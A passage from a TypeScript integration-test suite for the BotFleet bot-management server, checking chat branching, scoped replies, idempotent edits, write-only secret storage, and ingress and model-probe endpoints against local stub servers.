  it("closes the approvals a cancelled turn can no longer answer", async () => {
    // "Cancel turn" is a button ON the approval card, and a pending approval
    // owns the composer. Stopping the turn without closing its card leaves the
    // room blocked by a question whose asker is already gone.
    const stopped = await api("POST", "/api/groups/test-cancel-room/interrupt");
    expect(stopped.status).toBe(200);

    const room = (await api("GET", "/api/bots")).body.groups.find(
      (group: { id: string }) => group.id === "test-cancel-room",
    );
    const card = room.messages.find((message: { id: string }) => message.id === "cancel-card").card;
    expect(card.dismissed).toBe(true);
    expect(card.answered).toBe("unavailable");
  });

  it("rejects an empty message and explains an unavailable provider", async () => {
    const { body } = await api("GET", "/api/bots");
    const bot = body.bots[0];
    await api("PATCH", `/api/bots/${bot.id}`, { modelSelection: { instanceId: "ghost", model: "ghost-1" } });

    const empty = await api("POST", `/api/bots/${bot.id}/messages`, { text: "   " });
    expect(empty.status).toBe(400);

    // the seeded bot's selection points at the ghost instance — sending a
    // real message must fail loudly, not 202-and-hang
    const send = await api("POST", `/api/bots/${bot.id}/messages`, { text: "hello?" });
    expect(send.status).toBe(409);
    expect(send.body.error).toContain("unavailable");
    // a failed send never landed a user message, so the first-run quiz stays
    const afterFail = (await api("GET", "/api/bots")).body.bots.find((candidate: { id: string }) => candidate.id === bot.id);
    expect(afterFail.messages.find((m: { kind: string }) => m.kind === "options")?.card.dismissed).toBeFalsy();
  });

  it("drops duplicate self-echo messages that match recent bot text", async () => {
    const { body } = await api("GET", "/api/bots");
    const bot = body.bots[0];
    const greeting = bot.messages.find((m: { role: string; text?: string }) => m.role === "bot" && m.text);
    expect(greeting).toBeDefined();

    // Sending the exact bot greeting text back must be dropped as self-echo
    const echoed = await api("POST", `/api/bots/${bot.id}/messages`, { text: greeting.text });
    expect(echoed.status).toBe(200);
    expect(echoed.body.ignored).toBe("self_echo");
  });

  it("refuses to fork a message when the provider is unavailable, without mutating", async () => {
    const { body } = await api("GET", "/api/bots");
    const bot = body.bots[0];
    const before = bot.messages.length;

    // greeting is a bot message — not editable
    const greeting = bot.messages.find((m: { role: string }) => m.role === "bot");
    const notUser = await api("POST", `/api/bots/${bot.id}/messages/${greeting.id}/edit`, { text: "x" });
    expect(notUser.status).toBe(404);

    // no user message exists yet, so fabricate the check via the card id
    const card = bot.messages.find((m: { kind: string }) => m.kind === "options");
    const res = await api("POST", `/api/bots/${bot.id}/messages/${card.id}/edit`, { text: "x" });
    expect(res.status).toBe(404); // options card, not a user text message

    const empty = await api("POST", `/api/bots/${bot.id}/messages/${greeting.id}/edit`, { text: "  " });
    expect(empty.status).toBe(400);

    const after = await api("GET", "/api/bots");
    expect(after.body.bots[0].messages.length).toBe(before);
  });

  it("switches the active branch and reports the new leaf", async () => {
    const { body } = await api("GET", "/api/bots");
    const bot = body.bots[0];
    expect(bot.activeLeafId).toBe(bot.messages.at(-1).id);

    // pointing at the first message descends back to the newest leaf on
    // that (only) branch — a no-op switch, but it exercises the descent
    const res = await api("POST", `/api/bots/${bot.id}/active-branch`, { messageId: bot.messages[0].id });
    expect(res.status).toBe(200);
    expect(res.body.activeLeafId).toBe(bot.messages.at(-1).id);

    const missing = await api("POST", `/api/bots/${bot.id}/active-branch`, { messageId: "nope" });
    expect(missing.status).toBe(404);
  });

  it("accepts an intentional scoped reply that repeats a recent bot message", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    const path = `/api/bots/${bot.id}`;
    try {
      const greeting = bot.messages.find((row: { role: string; text?: string }) => row.role === "bot" && row.text);
      expect(greeting).toBeDefined();
      expect((await api("PATCH", path, { modelSelection: { instanceId: "claude", model: "claude-sonnet-5" } })).status).toBe(200);
      const scoped = {
        text: greeting.text, threadId: bot.threadId, replyToId: greeting.id,
        expectedReplyLeafId: bot.activeLeafId, idempotencyKey: crypto.randomUUID(),
      };
      expect((await api("POST", `${path}/messages`, scoped)).status).toBe(202);
      const snapshot = await api("GET", `/api/threads/${bot.threadId}/messages?limit=20`);
      expect(snapshot.body.messages).toContainEqual(expect.objectContaining({
        role: "user", text: greeting.text.trim(), replyToId: greeting.id, clientNonce: scoped.idempotencyKey,
      }));
    } finally {
      await api("POST", `${path}/interrupt`, {});
      await api("DELETE", path);
    }
  }, winSettleMs(20_000));

  it("accepts only active branch reply targets on current and retained bot tasks", async () => {
    const bot = (await api("POST", "/api/bots")).body.bot;
    const path = `/api/bots/${bot.id}`;
    const messages = `${path}/messages`;
    const transcript = async () =>
      (await api("GET", `/api/threads/${bot.threadId}/messages?limit=200`)).body.messages as Array<{
        id: string;
        text?: string;
        replyToId?: string;
      }>;
    const getBot = async () => (await api("GET", "/api/bots?messages=0")).body.bots.find(
      (candidate: { id: string }) => candidate.id === bot.id,
    );
    const stopTurn = async () => {
      expect((await api("POST", `${path}/interrupt`, {})).status).toBe(200);
      await expect.poll(async () => (await getBot()).busy, { timeout: winSettleMs(5_000) }).toBe(false);
    };
    const acceptedMessage = async (text: string) => {
      const row = (await transcript()).find((message) => message.text === text);
      expect(row).toBeDefined();
      return row!;
    };
    try {
      expect((await api("PATCH", path, { modelSelection: { instanceId: "claude", model: "claude-sonnet-5" } })).status).toBe(200);
      const ancestorText = "Shared beginning of the conversation";
      expect((await api("POST", messages, { text: ancestorText })).status).toBe(202);
      await stopTurn();
      const ancestor = await acceptedMessage(ancestorText);

      const originalText = "First version of the question";
      expect((await api("POST", messages, { text: originalText })).status).toBe(202);
      await stopTurn();
      const original = await acceptedMessage(originalText);

      const reply = {
        text: "Follow-up to the first version",
        replyToId: original.id,
        threadId: bot.threadId,
        idempotencyKey: "first-version-reply",
      };
      const receipt = await api("POST", messages, reply);
      expect(receipt.status).toBe(202);
      await stopTurn();
      const posted = await acceptedMessage(reply.text);
      expect(posted.replyToId).toBe(original.id);

      const replacementText = "Second version of the question";
      expect((await api("POST", `${messages}/${original.id}/edit`, { text: replacementText })).status).toBe(202);
      const running = await getBot();
      expect(running.busy).toBe(true);
      const activeReply = {
        text: "Reply to the shared beginning", replyToId: ancestor.id,
        threadId: bot.threadId, expectedReplyLeafId: running.activeLeafId, idempotencyKey: crypto.randomUUID(),
      };
      // A refused attempt must not consume this key or queue a second turn.
      expect((await api("POST", messages, activeReply)).status).toBe(429);
      await stopTurn();
      const before = await transcript();
      expect(before.filter((row) => row.text === activeReply.text)).toHaveLength(0);
      expect(before).toContainEqual(posted);
      const activeLeafId = (await getBot()).activeLeafId;
      expect(activeLeafId).toBe((await acceptedMessage(replacementText)).id);

      rmSync(fakeClaudeDump, { force: true });
      const staleReply = { ...reply, text: "Reply composed on the first version", idempotencyKey: "stale-version-reply" };
      expect((await api("POST", messages, staleReply)).status).toBe(404);
      expect((await api("POST", `${messages}/${posted.id}/edit`, {
        text: "Edit from the other branch",
      })).status).toBe(404);
      expect(await api("POST", messages, reply)).toEqual({
        status: receipt.status,
        body: { ...receipt.body, replayed: true },
      });
      expect(await transcript()).toEqual(before);
      expect(await getBot()).toMatchObject({ activeLeafId, busy: false });
      expect(existsSync(fakeClaudeDump)).toBe(false);

      expect(bot.supportsScopedReplies).toBe(true);
      expect(activeLeafId).toBe(activeReply.expectedReplyLeafId);
      for (const invalid of [
        { replyToId: null }, { expectedReplyLeafId: "" }, { busyDelivery: "steer" },
        { idempotencyKey: undefined }, { threadId: undefined }, { clientNonce: activeReply.idempotencyKey },
      ]) {
        expect((await api("POST", messages, { ...activeReply, ...invalid })).status).toBe(400);
      }
      expect((await api("POST", messages, {
        ...activeReply, expectedReplyLeafId: posted.id, idempotencyKey: crypto.randomUUID(),
      })).status).toBe(409);
      expect(await transcript()).toEqual(before);
      expect((await api("POST", messages, activeReply)).status).toBe(202);
      await expect.poll(() => existsSync(fakeClaudeDump), { timeout: winSettleMs(5_000) }).toBe(true);
      await stopTurn();
      expect(await acceptedMessage(activeReply.text)).toMatchObject({ replyToId: ancestor.id });
      const confirmed = await transcript();
      expect(confirmed.filter((row) => row.text === activeReply.text)).toHaveLength(1);
      expect((await api("POST", messages, activeReply)).body).toMatchObject({ ok: true, replayed: true });
      expect((await api("POST", messages, { ...activeReply, text: "Changed after receipt" })).status).toBe(409);
      expect((await api("POST", messages, { ...activeReply, expectedReplyLeafId: posted.id })).status).toBe(409);
      expect(await transcript()).toEqual(confirmed);

      const task = await api("POST", `${path}/tasks`, { title: "Keep the branched task in history" });
      expect(task.status).toBe(201);
      expect((await getBot()).threadId).not.toBe(bot.threadId);
      const retained = `${path}/threads/${bot.threadId}/messages`;
      const beforeRetained = await transcript();
      rmSync(fakeClaudeDump, { force: true });
      expect((await api("POST", retained, staleReply)).status).toBe(404);
      expect(await api("POST", retained, reply)).toEqual({
        status: receipt.status,
        body: { ...receipt.body, replayed: true },
      });
      expect(await transcript()).toEqual(beforeRetained);
      expect((await getBot()).busy).toBe(false);
      expect(existsSync(fakeClaudeDump)).toBe(false);
    } finally {
      await api("POST", `${path}/interrupt`, {});
      await api("DELETE", path);
    }
  }, winSettleMs(30_000));

  it("hosts exact scoped edit with one durable acceptance and refuses a superseded leaf", async () => {
    const created = await api("POST", "/api/bots");
    const bot = created.body.bot;
    expect(bot.supportsScopedConversationActions).toBe(true);
    const path = `/api/bots/${bot.id}`;
    const rosterBot = async () => (await api("GET", path)).body.bot;
    try {
      expect((await api("PATCH", path, { modelSelection: { instanceId: "claude", model: "claude-sonnet-5" } })).status).toBe(200);
      expect((await api("POST", `${path}/messages`, { text: "Original scoped prompt" })).status).toBe(202);
      expect((await api("POST", `${path}/interrupt`)).status).toBe(200);
      await expect.poll(async () => Boolean((await rosterBot())?.busy)).toBe(false);
      const current = (await api("GET", "/api/bots")).body.bots.find((item: { id: string }) => item.id === bot.id);
      const source = current.messages.find((item: { role: string; text?: string }) => item.role === "user" && item.text === "Original scoped prompt");
      const edit = `${path}/messages/${source.id}/edit`;
      const scope = {
        threadId: bot.threadId, expectedActiveLeafId: current.activeLeafId, requestId: crypto.randomUUID(),
        action: "edit", anchorMessageId: source.id, text: "Edited scoped prompt",
      };
      const mixed = await api("POST", edit, { scope, text: "Unscoped fallback" });
      expect(mixed.status).toBe(400);
      expect((await api("POST", edit, { scope, typo: true })).status).toBe(400);
      for (const body of [{ text: 123 }, { text: "Legacy", typo: true }]) {
        expect((await api("POST", edit, body)).status).toBe(400);
      }
      for (const body of [{ messageId: 123 }, { messageId: source.id, typo: true }]) {
        expect((await api("POST", `${path}/active-branch`, body)).status).toBe(400);
      }
      const change = {
        threadId: bot.threadId, expectedActiveLeafId: current.activeLeafId,
        requestId: crypto.randomUUID(), messageId: source.id,
      };
      for (const body of [{ scope: null, messageId: source.id }, { scope: change, messageId: source.id }, { scope: change, typo: true }]) {
        expect((await api("POST", `${path}/active-branch`, body)).status).toBe(400);
      }
      const accepted = await api("POST", edit, { scope });
      expect(accepted).toMatchObject({ status: 202, body: { ok: true, threadId: bot.threadId, messageId: expect.any(String) } });
      expect(accepted.body.activeLeafId).toBe(accepted.body.messageId);
      expect(await api("POST", edit, { scope })).toEqual(accepted);
      expect((await api("POST", edit, { scope: { ...scope, requestId: crypto.randomUUID() } })).status).toBe(409);
      const rows = (await api("GET", `/api/threads/${bot.threadId}/messages`)).body.messages;
      expect(rows.filter((item: { role: string; text?: string }) => item.role === "user" && item.text === scope.text)).toHaveLength(1);
    } finally {
      await api("POST", `${path}/interrupt`);
      await api("DELETE", path);
    }
  }, 20_000);

  it("refuses a box token the provider rejects, at the point of pasting", async () => {
    // the stub answers 401 for anything but the good token
    const bad = await api("PUT", "/api/config", { box: { token: "box_wrong" } });
    expect(bad.status).toBe(400);
    expect(String(bad.body.error)).toMatch(/rejected/i);
    const after = await api("GET", "/api/config");
    expect(after.body.box).toEqual({ configured: false });
  });

  it("saves config keys write-only and reports booleans", async () => {
    const before = await api("GET", "/api/config");
    expect(before.body.box).toEqual({ configured: false });

    const put = await api("PUT", "/api/config", { box: { token: "box_good" } });
    expect(put.status).toBe(200);
    expect(put.body.box).toEqual({ configured: true });
    expect(JSON.stringify(put.body)).not.toContain("box_good");

    const after = await api("GET", "/api/config");
    expect(after.body.box).toEqual({ configured: true });
    expect(JSON.stringify(after.body)).not.toContain("box_good");

    const nothing = await api("PUT", "/api/config", {});
    expect(nothing.status).toBe(400);
  });

  it("validates and persists the global room turn timeout", async () => {
    const before = await api("GET", "/api/config");
    expect(before.status).toBe(200);
    expect(before.body.rooms).toEqual({ turnTimeoutMinutes: 5 });

    for (const turnTimeoutMinutes of [0, 1.5, 1441, "20", null]) {
      const invalid = await api("PUT", "/api/config", { rooms: { turnTimeoutMinutes } });
      expect(invalid.status).toBe(400);
      expect(invalid.body.error).toContain("rooms.turnTimeoutMinutes");
    }

    const saved = await api("PUT", "/api/config", { rooms: { turnTimeoutMinutes: 20 } });
    expect(saved.status).toBe(200);
    expect(saved.body.rooms).toEqual({ turnTimeoutMinutes: 20 });

    const after = await api("GET", "/api/config");
    expect(after.body.rooms).toEqual({ turnTimeoutMinutes: 20 });

    const disk = JSON.parse(readFileSync(join(home, ".botfleet", "config.json"), "utf8"));
    expect(disk.rooms).toEqual({ turnTimeoutMinutes: 20 });

    await api("PUT", "/api/config", { rooms: { turnTimeoutMinutes: 5 } });
  });

  it("keeps Teach a skill off by default and persists an explicit opt-in", async () => {
    const before = await api("GET", "/api/config");
    expect(before.status).toBe(200);
    expect(before.body.features).toEqual({ skillRecorder: false, showToolCalls: true, summarizeToolCalls: true });

    const saved = await api("PATCH", "/api/config", {
      features: { skillRecorder: true },
    });
    expect(saved.status).toBe(200);
    expect(saved.body.features).toEqual({ skillRecorder: true, showToolCalls: true, summarizeToolCalls: true });

    const disk = JSON.parse(readFileSync(join(home, ".botfleet", "config.json"), "utf8"));
    expect(disk.features).toEqual({ skillRecorder: true });

    const tools = await api("PATCH", "/api/config", { features: { showToolCalls: true } });
    expect(tools.status).toBe(200);
    expect(tools.body.features).toEqual({ skillRecorder: true, showToolCalls: true, summarizeToolCalls: true });

    await api("PATCH", "/api/config", { features: { skillRecorder: false, showToolCalls: false, summarizeToolCalls: true } });
  });

  it("persists usage monitor URL and token without echoing the secret", async () => {
    const saved = await api("PATCH", "/api/config", {
      usage: { ingestUrl: "https://usage.example.com", ingestToken: "tok_secret" },
    });
    expect(saved.status).toBe(200);
    expect(saved.body.usage).toMatchObject({
      ingestUrl: "https://usage.example.com",
      hasToken: true,
    });
    expect(JSON.stringify(saved.body)).not.toContain("tok_secret");

    const disk = JSON.parse(readFileSync(join(home, ".botfleet", "config.json"), "utf8"));
    expect(disk.usage).toMatchObject({
      ingestUrl: "https://usage.example.com",
      ingestToken: "tok_secret",
    });

    const merged = await api("PATCH", "/api/config", {
      usage: { ingestUrl: "https://usage.example.com/app" },
    });
    expect(merged.status).toBe(200);
    expect(merged.body.usage.ingestUrl).toBe("https://usage.example.com/app");
    expect(merged.body.usage.hasToken).toBe(true);
    const afterDisk = JSON.parse(readFileSync(join(home, ".botfleet", "config.json"), "utf8"));
    expect(afterDisk.usage.ingestToken).toBe("tok_secret");

    const invalid = await api("PATCH", "/api/config", { usage: { ingestUrl: "usage.example.com" } });
    expect(invalid.status).toBe(400);
    expect(String(invalid.body.error)).toMatch(/absolute http/);

    await api("PATCH", "/api/config", { usage: { ingestUrl: "", ingestToken: "" } });
    const afterClear = await api("POST", "/api/telemetry/test");
    expect(afterClear.status).toBe(200);
    expect(afterClear.body.ok).toBe(false);
    expect(String(afterClear.body.error)).toMatch(/token/i);
  });

  // Diagnostics: the DSN is a write key.  /api/config is broadcast to every
  // window and, with Remote Access on, travels the tunnel, so it may carry
  // the ingest host and nothing more.  The renderer route is the one place
  // the whole DSN is allowed out, and only over loopback.
  it("keeps the Sentry DSN off the broadcast config frame and serves it on the renderer route", async () => {
    // A deliberately fake DSN.  It is never captured against, so nothing on
    // this path opens a socket to it.
    const dsn = "https://abc123@o0.ingest.sentry.io/1";
    try {
      const before = await api("GET", "/api/observability");
      expect(before.status).toBe(200);
      expect(before.body).toMatchObject({
        configured: false,
        enabled: false,
        requestedEnabled: true,
        source: "none",
        dsn: null,
      });

      const unconfigured = await api("POST", "/api/observability/test");
      expect(unconfigured.status).toBe(200);
      expect(unconfigured.body.ok).toBe(false);
      expect(String(unconfigured.body.error)).toMatch(/dsn/i);

      const saved = await api("PATCH", "/api/config", {
        observability: { sentryDsn: dsn, environment: "staging", tracesSampleRate: 0 },
      });
      expect(saved.status).toBe(200);
      expect(saved.body.observability).toMatchObject({
        configured: true,
        enabled: true,
        hasDsn: true,
        host: "o0.ingest.sentry.io",
        source: "config",
        environment: "staging",
        // an explicit zero is a real choice, not a missing value that
        // should fall back to the 0.2 default
        tracesSampleRate: 0,
        logsEnabled: true,
      });
      expect(saved.body.observability.dsn).toBeUndefined();
      expect(JSON.stringify(saved.body)).not.toContain("abc123");

      const disk = JSON.parse(readFileSync(join(home, ".botfleet", "config.json"), "utf8"));
      expect(disk.observability).toMatchObject({ sentryDsn: dsn, environment: "staging" });

      // the renderer cannot start a browser SDK on a host and a project id
      const runtime = await api("GET", "/api/observability");
      expect(runtime.status).toBe(200);
      expect(runtime.body).toMatchObject({ configured: true, enabled: true, source: "config", dsn });

      // the kill switch is explicit and takes effect without a restart
      const off = await api("PATCH", "/api/config", { observability: { enabled: false } });
      expect(off.status).toBe(200);
      expect(off.body.observability).toMatchObject({ configured: true, hasDsn: true, enabled: false });
      const afterOff = await api("GET", "/api/observability");
      expect(afterOff.body.enabled).toBe(false);
      expect(afterOff.body.requestedEnabled).toBe(false);
      const refused = await api("POST", "/api/observability/test");
      expect(refused.body.ok).toBe(false);
      expect(String(refused.body.error)).toMatch(/turned off/i);

      const invalid = await api("PATCH", "/api/config", { observability: { sentryDsn: "http://k@example.com/1" } });
      expect(invalid.status).toBe(400);
      expect(String(invalid.body.error)).toMatch(/DSN/);
    } finally {
      await api("PATCH", "/api/config", { observability: { sentryDsn: "", enabled: true, environment: "" } });
    }

    const cleared = await api("GET", "/api/observability");
    expect(cleared.body).toMatchObject({ configured: false, enabled: false, dsn: null });
  });

  it("persists autoUpdate and ingress without reloading providers", async () => {
    try {
      const saved = await api("PATCH", "/api/config", {
        autoUpdate: { enabled: true },
        ingress: { publicUrl: "https://hooks.example.com" },
      });
      expect(saved.status).toBe(200);
      expect(saved.body.autoUpdate).toMatchObject({ enabled: true });
      // configStatus now also reports the `enabled` flag (defaulting to
      // true); the equality check would break every time that field grows.
      expect(saved.body.ingress).toMatchObject({ publicUrl: "https://hooks.example.com" });

      const disk = JSON.parse(readFileSync(join(home, ".botfleet", "config.json"), "utf8"));
      expect(disk.autoUpdate).toEqual({ enabled: true });
      expect(disk.ingress).toEqual({ publicUrl: "https://hooks.example.com" });

      const invalid = await api("PATCH", "/api/config", { ingress: { publicUrl: "hooks.example.com" } });
      expect(invalid.status).toBe(400);

      // disabling the public URL keeps the value on disk but stops the
      // webhook receiver from advertising it
      const disabled = await api("PATCH", "/api/config", {
        ingress: { publicUrl: "https://hooks.example.com", enabled: false },
      });
      expect(disabled.status).toBe(200);
      expect(disabled.body.ingress).toMatchObject({
        publicUrl: "https://hooks.example.com",
        enabled: false,
      });
      const diskAfter = JSON.parse(readFileSync(join(home, ".botfleet", "config.json"), "utf8"));
      expect(diskAfter.ingress).toEqual({
        publicUrl: "https://hooks.example.com",
        enabled: false,
      });
      const status = await api("GET", "/api/webhooks");
      expect(status.body.ingress.baseUrl).toMatch(/127\.0\.0\.1/);
    } finally {
      await api("PATCH", "/api/config", {
        autoUpdate: { enabled: false },
        ingress: { publicUrl: "" },
      });
    }
  });

  it("POST /api/ingress/test reports a clear failure for malformed URLs", async () => {
    const missing = await api("POST", "/api/ingress/test", { publicUrl: "" });
    expect(missing.status).toBe(200);
    expect(missing.body.ok).toBe(false);
    expect(String(missing.body.reason)).toMatch(/enter a public url/i);

    const wrongScheme = await api("POST", "/api/ingress/test", { publicUrl: "ftp://hooks.example.com" });
    expect(wrongScheme.status).toBe(200);
    expect(wrongScheme.body.ok).toBe(false);
    expect(String(wrongScheme.body.reason)).toMatch(/http|https/);

    const credentials = await api("POST", "/api/ingress/test", {
      publicUrl: "https://user:pass@hooks.example.com",
    });
    expect(credentials.status).toBe(200);
    expect(credentials.body.ok).toBe(false);
    expect(String(credentials.body.reason)).toMatch(/credentials/);
  });

  it("POST /api/ingress/test refuses non-JSON content types", async () => {
    const response = await fetch(`${BASE}/api/ingress/test`, {
      method: "POST",
      headers: { "content-type": "text/plain" },
      body: "https://hooks.example.com",
    });
    expect(response.status).toBe(415);
  });

  it("POST /api/instances/probe-models answers what a connection actually serves", async () => {
    // The server runs in a child process, so a mocked fetch here would not
    // intercept its probe.  A real local endpoint, exercised over the wire.
    const seen: string[] = [];
    const endpoint = createServer((req, res) => {
      seen.push(req.url ?? "");
      if (req.url === "/v1/models" && req.headers.authorization === "Bearer probe-key") {
        res.writeHead(200, { "content-type": "application/json" });
        res.end(JSON.stringify({ data: [{ id: "meta-llama/llama-3.3-70b-instruct" }, { id: "qwen3-32b" }, { id: "qwen3-32b" }] }));
        return;
      }
      res.writeHead(401).end("no");
    });
    await new Promise<void>((resolve) => endpoint.listen(0, "127.0.0.1", resolve));
    // SAFETY: a bound `net` listener always reports a port; the assertions below read it back.
    const port = (endpoint.address() as { port: number }).port;
    try {
      const found = await api("POST", "/api/instances/probe-models", {
        endpoint: `http://127.0.0.1:${port}/v1`,
        key: "probe-key",
      });
      expect(found.status).toBe(200);
      expect(found.body.ok).toBe(true);
      // The duplicate id is collapsed: the textarea is a list to edit, not a
      // copy of the provider's array.
      expect(found.body.models).toEqual(["meta-llama/llama-3.3-70b-instruct", "qwen3-32b"]);
      expect(seen).toContain("/v1/models");

      // A rejected key is reported as the status it came back with, so the UI
      // can say "that endpoint rejected the API key" instead of "failed".
      const rejected = await api("POST", "/api/instances/probe-models", {
        endpoint: `http://127.0.0.1:${port}/v1`,
        key: "wrong-key",
      });
      expect(rejected.status).toBe(200);
      expect(rejected.body.ok).toBe(false);
      expect(rejected.body.status).toBe(401);
      expect(rejected.body.models).toEqual([]);

      // A malformed endpoint is refused before anything is sent to it.
      const bad = await api("POST", "/api/instances/probe-models", { endpoint: "not a url" });
      expect(bad.status).toBe(400);
    } finally {
      await new Promise<void>((resolve) => endpoint.close(() => resolve()));
    }
  });

  it("POST /api/instances/probe-models refuses a body that is not JSON", async () => {
    // Same CSRF gate as every other mutating route: a page elsewhere on this
    // machine must not be able to ride the harness into fetching a URL.
    const res = await fetch(`${BASE}/api/instances/probe-models`, {
      method: "POST",
      headers: { "content-type": "text/plain" },
      body: "endpoint=http://example.invalid",
    });
    expect(res.status).toBe(415);
  });

  it("POST /api/instances creates an OpenAI-compatible engine with no hand-typed models", async () => {
    // The empty-list refusal and the driver's own `/models` probe were mutually
    // exclusive: a non-empty config list is exactly what suppresses the probe,
    // so every engine added through the UI had to have its models retyped by
    // hand.  Blank is allowed now, and discovery fills it in.
    const endpoint = createServer((req, res) => {
      if (req.url === "/v1/models") {
        res.writeHead(200, { "content-type": "application/json" });
        res.end(JSON.stringify({ data: [{ id: "discovered-model" }] }));
        return;
      }
      res.writeHead(404).end("no");
    });
    await new Promise<void>((resolve) => endpoint.listen(0, "127.0.0.1", resolve));
    // SAFETY: a bound `net` listener always reports a port; the body below reads it back.
    const port = (endpoint.address() as { port: number }).port;
    const created = await api("POST", "/api/instances", {
      name: "Discovered fixture",
      endpoint: `http://127.0.0.1:${port}/v1`,
    });
    expect(created.status).toBe(201);
    try {
      const listed = await api("GET", "/api/instances");
      // SAFETY: the harness's own JSON answer, read back by its test; the assertions below check it.
      const instance = listed.body.instances.find((i: { instanceId: string }) => i.instanceId === created.body.instanceId);
      expect(instance).toBeTruthy();
      // Either the endpoint's own answer or the driver's documented fallback
      // is acceptable; a blank catalog is not.
      expect(instance.models.options.length).toBeGreaterThan(0);
    } finally {
      await api("DELETE", `/api/instances/${created.body.instanceId}`);
      await new Promise<void>((resolve) => endpoint.close(() => resolve()));
    }
  });

  it("POST /api/ingress/test reports the tunnel when Cloudflare is in front", async () => {
    // The server runs in a child process, so mocking globalThis.fetch here
    // would not intercept its probe.  Spin up a real local HTTP server and
    // point the probe at it so the test exercises the live follow / parse
    // path without depending on the public internet.
    const fakeOrigin = createServer((_req, res) => {
      res.writeHead(200, {
        server: "cloudflare",
        "cf-ray": "8a1b2c3d4e5f6789-SJC",
      });
      res.end("ok");
    });
    await new Promise<void>((resolve) => fakeOrigin.listen(0, "127.0.0.1", resolve));
    const port = (fakeOrigin.address() as { port: number }).port;
    try {
      const result = await api("POST", "/api/ingress/test", { publicUrl: `http://127.0.0.1:${port}` });
      expect(result.status).toBe(200);
      expect(result.body.ok).toBe(true);
      expect(result.body.tunnel).toBe("cloudflare");
      expect(String(result.body.reason)).toMatch(/cloudflare/i);
    } finally {
      await new Promise<void>((resolve) => fakeOrigin.close(() => resolve()));
    }
  });

  it("POST /api/ingress/test reports 5xx as a failure that still names the tunnel", async () => {
    const fakeOrigin = createServer((_req, res) => {
      res.writeHead(502, { server: "caddy" });
      res.end("upstream");
    });
    await new Promise<void>((resolve) => fakeOrigin.listen(0, "127.0.0.1", resolve));
    const port = (fakeOrigin.address() as { port: number }).port;
    try {
      const result = await api("POST", "/api/ingress/test", { publicUrl: `http://127.0.0.1:${port}` });
      expect(result.status).toBe(200);
      expect(result.body.ok).toBe(false);
      expect(result.body.tunnel).toBe("caddy");
      expect(String(result.body.reason)).toMatch(/502/);
    } finally {
      await new Promise<void>((resolve) => fakeOrigin.close(() => resolve()));
    }
  });

  it("POST /api/ingress/test accepts /api/health only with a real BotFleet payload", async () => {
    const fakeOrigin = createServer((_req, res) => {
      res.writeHead(200, { "content-type": "application/json", server: "cloudflare", "cf-ray": "abc-SJC" });
      res.end(JSON.stringify({ app: "botfleet", pid: 4242, static: true }));
    });
    await new Promise<void>((resolve) => fakeOrigin.listen(0, "127.0.0.1", resolve));
    const port = (fakeOrigin.address() as { port: number }).port;
    try {
      const result = await api("POST", "/api/ingress/test", {
        publicUrl: `http://127.0.0.1:${port}/api/health`,
      });
      expect(result.status).toBe(200);
      expect(result.body.ok).toBe(true);
      expect(result.body.tunnel).toBe("cloudflare");
    } finally {
      await new Promise<void>((resolve) => fakeOrigin.close(() => resolve()));
    }
  });

  it("POST /api/ingress/test rejects an /api/health probe that answers 200 without the BotFleet payload", async () => {
    // Stands in for a Cloudflare Access login page: the probe follows the
    // redirect, the edge answers 200, but the body is not BotFleet's own
    // health JSON, so this must not read as a live origin.
    const fakeOrigin = createServer((_req, res) => {
      res.writeHead(200, { "content-type": "text/html", server: "cloudflare", "cf-ray": "abc-SJC" });
      res.end("<html>Sign in to continue</html>");
    });
    await new Promise<void>((resolve) => fakeOrigin.listen(0, "127.0.0.1", resolve));
    const port = (fakeOrigin.address() as { port: number }).port;
    try {
      const result = await api("POST", "/api/ingress/test", {
        publicUrl: `http://127.0.0.1:${port}/api/health`,
      });
      expect(result.status).toBe(200);
      expect(result.body.ok).toBe(false);
      expect(String(result.body.reason)).toMatch(/BotFleet health payload/i);
    } finally {
      await new Promise<void>((resolve) => fakeOrigin.close(() => resolve()));
    }
  });

  it(
    "POST /api/ingress/test does not hang when /api/health answers promptly but stalls its body",
    { timeout: 15_000 },
    async () => {
      // Regression for a P2 finding: headers must arrive fast while the body
      // never finishes, so a probe that only bounds `fetch()` itself (and
      // clears the abort timer once headers land) would leave
      // `response.json()` unbounded and hang forever. The fix keeps the
      // 5s abort timer armed through body consumption.
      const fakeOrigin = createServer((_req, res) => {
        res.writeHead(200, { "content-type": "application/json", server: "cloudflare" });
        res.write('{"app":"botfleet"'); // never closes the object, never calls res.end()
      });
      await new Promise<void>((resolve) => fakeOrigin.listen(0, "127.0.0.1", resolve));
      const port = (fakeOrigin.address() as { port: number }).port;
      try {
        const started = Date.now();
        const result = await api("POST", "/api/ingress/test", {
          publicUrl: `http://127.0.0.1:${port}/api/health`,
        });
        const elapsedMs = Date.now() - started;
        expect(result.status).toBe(200);
        expect(result.body.ok).toBe(false);
        // Bounded by the probe's own 5s abort timer, not left hanging on the
        // stalled body. Generous slack above the 5s bound for CI jitter.
        expect(elapsedMs).toBeLessThan(9_000);
      } finally {
        fakeOrigin.closeAllConnections();
        await new Promise<void>((resolve) => fakeOrigin.close(() => resolve()));
      }
    },
  );

  it("POST /api/ingress/test reports a fetch error when the origin is unreachable", async () => {
    // A local port that nothing is listening on: the OS rejects the
    // connection with ECONNREFUSED, which is exactly the upstream-originated
    // error we want the server to surface.
    const result = await api("POST", "/api/ingress/test", { publicUrl: "http://127.0.0.1:1" });
    expect(result.status).toBe(200);
    expect(result.body.ok).toBe(false);
    expect(String(result.body.reason)).toMatch(/ECONNREFUSED|did not answer|fetch failed/i);
  });

  it("GET /api/infisical/status reports unconfigured state and field rows without secrets", async () => {
    const res = await api("GET", "/api/infisical/status");
    expect(res.status).toBe(200);
    expect(res.body.infisical).toBeDefined();
    expect(res.body.infisical.configured).toBe(false);
    expect(Array.isArray(res.body.fields)).toBe(true);
    for (const field of res.body.fields) {
      if (field.secret) expect(field.value).toBeNull();
    }
  });

  it("names ~/.mmx/config.json on the MiniMax ENDPOINT row when that file chooses the host", async () => {
    // The row has to report the endpoint actually in effect.  With no
    // workspace url saved, the reserved MiniMax instance calls whatever host
    // ~/.mmx/config.json names — so a blank field with no badge told the
    // operator "MiniMax's global host" while turns went to the China region.
    // Only the PATH ever reaches the payload; the file's contents do not,
    // exactly as for the key row beside it.
    const urlRow = async () =>
      (await api("GET", "/api/infisical/status")).body.fields.find((f: any) => f.id === "minimax.url");
    expect((await urlRow()).elsewhere).toBeNull();

    const mmxDir = join(home, ".mmx");
    mkdirSync(mmxDir, { recursive: true });
    try {
      // No api_key in here on purpose: this asserts the ENDPOINT probe alone.
